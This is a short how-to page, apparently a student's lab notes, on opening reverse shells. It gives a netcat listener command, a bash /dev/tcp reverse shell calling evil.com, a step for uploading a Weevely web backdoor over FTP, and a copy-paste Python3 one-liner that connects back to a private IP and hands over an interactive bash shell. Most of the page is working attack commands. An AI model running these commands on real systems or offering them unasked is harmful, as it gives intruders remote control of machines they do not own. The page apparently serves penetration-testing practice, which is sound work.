## Bash Reverse Shell

Source: [Here](https://www.gnucitizen.org/blog/reverse-shell-with-bash/)

Step 1: Start a listener on the host box, in this case Kali

> nc -nlvp 4449

Step 2: Connect to your host box from the target server

> $ exec 5<>/dev/tcp/evil.com/8080
> 
> $ cat <&5 | while read line; do $line 2>&5 >&5; done

Step 3: On your host box, test a few commands underneath the listener. It should be executing on the target box and returning input to your host box

***

### Wireshark Traffic 

![image](https://user-images.githubusercontent.com/71235453/205957970-cdf47eba-ed41-4f35-afe2-b0637670c92f.png)

Follow the TCP stream of a packet between the target and host box

*** 

## Reverse Shell Pippin

Using Weevely ([Here's](https://github.com/5huckle/OFFICIALTECHJOURNAL/wiki/Weevely-Webshells) a reference), generate a weevely backdoor and upload it to the target server via FTP

> ftp -i 10.0.5.25

*** 

## Python Reverse Shell

Python is capable of using one-liners to open a reverse shell on servers and connecting to a nc listening port. 

Check which version, if any, of python is available on the target

> which python

If this yields no positive results, try substituting python for python3 or python2. You may need to update the one liner accordingly. 

### Python3 one liner Reverse Shell

> python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.17.105",4449));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/bash","-i"]);' # copy and paste this into the target box AFTER running 'nc -nlvp 4449', replace the 10.0.17.105 and 4449 with appropriate IP and Port